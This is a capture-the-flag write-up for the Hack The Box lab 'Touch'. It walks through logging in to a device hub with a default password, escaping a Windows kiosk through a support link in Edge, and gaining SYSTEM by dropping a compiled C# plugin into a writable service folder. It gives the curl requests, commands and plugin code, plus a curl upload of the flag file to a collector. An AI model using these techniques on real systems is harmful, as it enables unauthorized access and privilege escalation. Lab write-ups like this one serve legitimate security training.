# Technical writeup: HTB Touch

Scope: authorized HTB lab. Target: Windows, Nexion DeviceHub on port 8443 (plain HTTP), RDP on 3389.

## 1. Web enumeration

```bash
curl http://<ip>:8443/api/status
# {"device":"Nexion DeviceHub DH-100","serial":"<redacted>",...}
```

The login tooltip says the default password is the device serial. `POST /login` with `password=<serial>` sets a session cookie and redirects to `/dashboard`.

The dashboard HTML contains the RDP credentials in inline JavaScript:

```html
<span onclick="toggleCred('dsp1','<redacted>')">show</span>
```

User: `KioskUser`.

## 2. Kiosk escape

RDP session shows an HTB Airways check-in kiosk. The Layover clue (`Jenny Crawford` / `<redacted>`) is a decoy. The booking lookup returns "Booking not found".

Real path:

1. Power off the scanner from the management API:
   ```bash
   curl -b cookies.txt -X POST -H 'Content-Type: application/json' \
     -d '{"powered":false}' http://<ip>:8443/api/scanner/power
   ```
2. Trigger a test scan: `POST /api/scan` → 503 `SCN-ERR-4092, scanner is offline`, with a clickable support link.
3. Clicking the link opens full Edge with an address bar.
4. Navigate to `file:///C:/Windows/System32/cmd.exe`; Edge downloads it, and clicking the downloaded file gives a shell as `KioskUser`.

## 3. User flag

```cmd
type C:\Users\KioskUser\Desktop\user.txt
```

## 4. Privilege escalation to SYSTEM

Enumerate the printer service paths:

```cmd
dir "C:\Program Files\Nexion Systems\Printer\publish\plugins"
```

`KioskUser` can write there. Create a C# plugin that reads `C:\Users\Administrator\Desktop\root.txt` and writes the contents to `C:\ProgramData\Nexion\flag_out.txt`:

```csharp
public class NexionFlagPlugin {
  public void Initialize() {
    File.WriteAllText(@"C:\ProgramData\Nexion\flag_out.txt",
      File.ReadAllText(@"C:\Users\Administrator\Desktop\root.txt"));
  }
}
```

Compile and trigger with the target's compiler (8.3 short path avoids quoting failures):

```cmd
cd C:\Windows\Microsoft.NET\Framework64\v4.0.30319
csc /target:library /out:C:\ProgramData\Nexion\NexionFlagReader.dll C:\ProgramData\Nexion\Plugin.cs
cd C:\PROGRA~1\NEXION~1\Printer\publish\plugins
copy C:\ProgramData\Nexion\NexionFlagReader.dll
type nul > C:\ProgramData\Nexion\printer-restart.trigger
type C:\ProgramData\Nexion\flag_out.txt
```

## 5. Exact flag capture

Screenshot reading was unreliable; two submissions were rejected. We served a batch file over HTTP, downloaded it with `curl --noproxy '*'`, and used `curl --data-binary @flag_out.txt` to POST the exact bytes to a local collector.

## Evidence

- User: `<redacted>`
- Root: `<redacted>`
- HTB: "You have solved Touch!"
